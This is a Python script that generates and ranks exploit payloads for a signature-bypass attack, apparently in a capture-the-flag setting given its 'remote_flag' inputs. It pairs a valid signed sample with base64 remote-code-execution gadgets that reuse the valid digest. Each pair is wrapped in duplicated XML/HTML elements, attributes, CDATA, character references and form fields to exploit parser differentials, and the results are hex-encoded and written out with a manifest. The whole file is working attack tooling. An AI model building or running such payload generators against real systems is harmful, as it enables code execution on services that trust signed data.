#!/usr/bin/env python3
"""Build a compact queue for XML/HTML-style inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-xml-html-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def text_elem(name: bytes, value: bytes) -> bytes:
    return b"<" + name + b">" + value + b"</" + name + b">"


def cdata_elem(name: bytes, value: bytes) -> bytes:
    return b"<" + name + b"><![CDATA[" + value + b"]]></" + name + b">"


def charrefs(value: bytes) -> bytes:
    return b"".join(f"&#x{byte:02x};".encode("ascii") for byte in value)


def attr(value: bytes) -> bytes:
    return value.replace(b"&", b"&amp;").replace(b'"', b"&quot;").replace(b"<", b"&lt;").replace(b">", b"&gt;")


def xml_pair(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return text_elem(payload_key, b64_value) + text_elem(digest_key, digest_value)


def xml_record(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return b"<record>" + xml_pair(payload_key, digest_key, b64_value, digest_value) + b"</record>"


def xml_attr_item(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return b"<item " + payload_key + b'="' + attr(b64_value) + b'" ' + digest_key + b'="' + attr(digest_value) + b'"/>'


def html_input(name: bytes, value: bytes) -> bytes:
    return b'<input name="' + name + b'" value="' + attr(value) + b'">'


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    grammar = str(rec.get("grammar", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or pattern in {"xml_current_next", "html_form_active_next"}:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "cdata" in pattern:
        value += 35
    if grammar == "html" and ("input" in pattern or "textarea" in pattern):
        value += 25
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"grammar:{rec.get('grammar')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_xml_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_pair = xml_pair(payload_key, digest_key, valid_b64, valid_digest)
        rce_pair = xml_pair(payload_key, digest_key, rce_b64, valid_digest)
        rows.extend(
            [
                ("xml_duplicate_elements_valid_then_rce", fieldset, b"<root>" + valid_pair + rce_pair + b"</root>"),
                ("xml_duplicate_elements_rce_then_valid", fieldset, b"<root>" + rce_pair + valid_pair + b"</root>"),
                ("xml_records_valid_then_rce", fieldset, b"<root>" + xml_record(payload_key, digest_key, valid_b64, valid_digest) + xml_record(payload_key, digest_key, rce_b64, valid_digest) + b"<active>1</active></root>"),
                ("xml_records_rce_then_valid", fieldset, b"<root>" + xml_record(payload_key, digest_key, rce_b64, valid_digest) + xml_record(payload_key, digest_key, valid_b64, valid_digest) + b"<active>0</active></root>"),
                (
                    "xml_current_next",
                    fieldset,
                    b"<root><current>" + valid_pair + b"</current><next>" + rce_pair + b"</next><active>next</active></root>",
                ),
                (
                    "xml_next_current",
                    fieldset,
                    b"<root><next>" + rce_pair + b"</next><current>" + valid_pair + b"</current><active>current</active></root>",
                ),
                (
                    "xml_attr_items_valid_then_rce",
                    fieldset,
                    b"<root>" + xml_attr_item(payload_key, digest_key, valid_b64, valid_digest) + xml_attr_item(payload_key, digest_key, rce_b64, valid_digest) + b"</root>",
                ),
                (
                    "xml_attr_items_rce_then_valid",
                    fieldset,
                    b"<root>" + xml_attr_item(payload_key, digest_key, rce_b64, valid_digest) + xml_attr_item(payload_key, digest_key, valid_b64, valid_digest) + b"</root>",
                ),
            ]
        )
    rows.extend(
        [
            (
                "xml_cdata_valid_then_rce",
                "inner",
                b"<root>" + cdata_elem(b"save", valid_b64 + valid_digest) + cdata_elem(b"next", rce_b64 + valid_digest) + b"</root>",
            ),
            (
                "xml_cdata_rce_then_valid",
                "inner",
                b"<root>" + cdata_elem(b"save", rce_b64 + valid_digest) + cdata_elem(b"next", valid_b64 + valid_digest) + b"</root>",
            ),
            (
                "xml_charref_valid_then_rce",
                "inner",
                b"<root>" + text_elem(b"save", charrefs(valid_b64 + valid_digest)) + text_elem(b"next", charrefs(rce_b64 + valid_digest)) + b"</root>",
            ),
            (
                "xml_comment_valid_rce_node",
                "inner",
                b"<root><!--" + valid_b64 + valid_digest + b"-->" + cdata_elem(b"save", rce_b64 + valid_digest) + b"</root>",
            ),
        ]
    )
    return rows


def make_html_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_inputs = html_input(payload_key, valid_b64) + html_input(digest_key, valid_digest)
        rce_inputs = html_input(payload_key, rce_b64) + html_input(digest_key, valid_digest)
        rows.extend(
            [
                ("html_inputs_valid_then_rce", fieldset, b"<form>" + valid_inputs + rce_inputs + b"</form>"),
                ("html_inputs_rce_then_valid", fieldset, b"<form>" + rce_inputs + valid_inputs + b"</form>"),
                (
                    "html_data_attrs_valid_then_rce",
                    fieldset,
                    b'<div class="save" data-'
                    + payload_key
                    + b'="'
                    + attr(valid_b64)
                    + b'" data-'
                    + digest_key
                    + b'="'
                    + attr(valid_digest)
                    + b'"></div><div class="save" data-'
                    + payload_key
                    + b'="'
                    + attr(rce_b64)
                    + b'" data-'
                    + digest_key
                    + b'="'
                    + attr(valid_digest)
                    + b'"></div>',
                ),
                (
                    "html_data_attrs_rce_then_valid",
                    fieldset,
                    b'<div class="save" data-'
                    + payload_key
                    + b'="'
                    + attr(rce_b64)
                    + b'" data-'
                    + digest_key
                    + b'="'
                    + attr(valid_digest)
                    + b'"></div><div class="save" data-'
                    + payload_key
                    + b'="'
                    + attr(valid_b64)
                    + b'" data-'
                    + digest_key
                    + b'="'
                    + attr(valid_digest)
                    + b'"></div>',
                ),
                (
                    "html_form_active_next",
                    fieldset,
                    b'<form data-active="next"><section id="current">' + valid_inputs + b'</section><section id="next">' + rce_inputs + b"</section></form>",
                ),
                (
                    "html_form_active_current",
                    fieldset,
                    b'<form data-active="current"><section id="next">' + rce_inputs + b'</section><section id="current">' + valid_inputs + b"</section></form>",
                ),
            ]
        )
    rows.extend(
        [
            (
                "html_textarea_valid_then_rce",
                "inner",
                b'<textarea name="save">' + valid_b64 + valid_digest + b'</textarea><textarea name="save">' + rce_b64 + valid_digest + b"</textarea>",
            ),
            (
                "html_textarea_rce_then_valid",
                "inner",
                b'<textarea name="save">' + rce_b64 + valid_digest + b'</textarea><textarea name="save">' + valid_b64 + valid_digest + b"</textarea>",
            ),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for grammar, maker in (("xml", make_xml_records), ("html", make_html_records)):
            for pattern_name, fieldset, inner in maker(valid_b64, valid_digest, rce_b64):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{grammar}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_xml_html",
                        "rce_variant": variant_name,
                        "grammar": grammar,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE base64 are encoded as XML/HTML repeated elements, attributes, CDATA, charrefs, form fields, or textareas",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_xml_html_rank"] = idx
        rec["inner_xml_html_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"grammars": {}, "patterns": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("grammars", str(rec.get("grammar"))),
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
